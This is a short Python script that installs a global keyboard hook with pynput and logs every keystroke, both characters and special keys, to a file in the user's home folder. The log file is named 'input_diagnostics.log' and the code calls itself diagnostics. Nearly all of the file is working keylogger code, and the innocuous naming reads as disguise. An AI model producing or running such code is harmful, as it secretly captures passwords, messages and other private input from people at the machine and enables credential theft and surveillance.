import logging
import sys
import pynput 
from pathlib import Path
from pynput import keyboard
# 1. Use the standard logging module to handle file I/O safely.
# This automatically appends to the file ('a' mode) instead of overwriting ('w').
# Get current Windows user's home directory
user_dir = Path.home()

# Create logs directory
log_dir = user_dir / "logs"
log_dir.mkdir(parents=True, exist_ok=True)

# Define log file
log_file = log_dir / "input_diagnostics.log"

# Configure logging
logging.basicConfig(
    filename=str(log_file),
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s"
)

def on_press(key):
    try:
        # 2. Handle standard alphanumeric keys
        if hasattr(key, 'char') and key.char is not None:
            log_message = f"Character Input: {key.char}"
        else:
            # 3. Handle special keys (Ctrl, Alt, Shift, Enter, etc.) systematically
           log_message = f"Special Key: {key}"
            
        # Write to log immediately to prevent data loss if the process is terminated
        logging.info(log_message)
        
    except AttributeError as e:
        logging.error(f"Attribute error processing key: {e}")
    except Exception as e:
        # 4. Prevent the listener from crashing due to unexpected write/processing errors
        logging.error(f"Unexpected error during input processing: {e}")


if __name__ == "__main__":

    try:
        # 5. Wrap the listener execution in a try-except block to handle system interrupts
        with keyboard.Listener(on_press=on_press) as listener:
            listener.join()
    except PermissionError:
        print("Error: Insufficient permissions to register global input hooks.", file=sys.stderr)
    except Exception as e:
        print(f"Initialization failed: {e}", file=sys.stderr)
